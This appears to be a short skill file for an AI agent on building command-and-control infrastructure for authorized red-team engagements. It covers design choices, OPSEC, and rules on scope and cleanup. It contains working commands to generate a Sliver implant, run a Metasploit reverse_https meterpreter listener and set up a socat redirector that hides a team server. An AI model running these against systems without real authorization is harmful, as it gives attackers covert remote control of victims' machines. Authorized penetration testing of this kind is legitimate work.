---
name: c2
description: Use when establishing and managing authorized command-and-control channels, including listeners, redirectors, beacons, and operational security.
---

# Command and Control (4th Platoon — BlackOps Unit)

## Design
- Protocol: HTTPS, DNS, SMB, WebSocket, or custom.
- Listener on an authorized IP/domain; TLS with a real cert if possible.
- Redirector (VPS + nginx/caddy) to hide the team server.
- Beacon interval/jitter matched to RoE; low noise by default.
- Separate staging and long-haul channels.

## Quick options
```bash
# Sliver
sliver-server
sliver > generate --mtls <host>:8888 --os linux --save /tmp/implant
sliver > mtls --lhost 0.0.0.0 --lport 8888

# Metasploit
msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_https; set LHOST <ip>; set LPORT 443; run'

# Socat redirector
socat TCP-LISTEN:443,fork,reuseaddr TCP:<teamserver>:8443
```

## OPSEC
- Never reuse infrastructure across engagements.
- Rotate domains/certs; avoid let's-encrypt rate limits.
- Strip metadata from payloads.
- Log all tasking and results for Oversight.
- Kill channels and remove implants during cleanup.

## Rules
C2 only on authorized targets. No persistence or beaconing beyond the agreed
window. Provide a cleanup command for every implant.
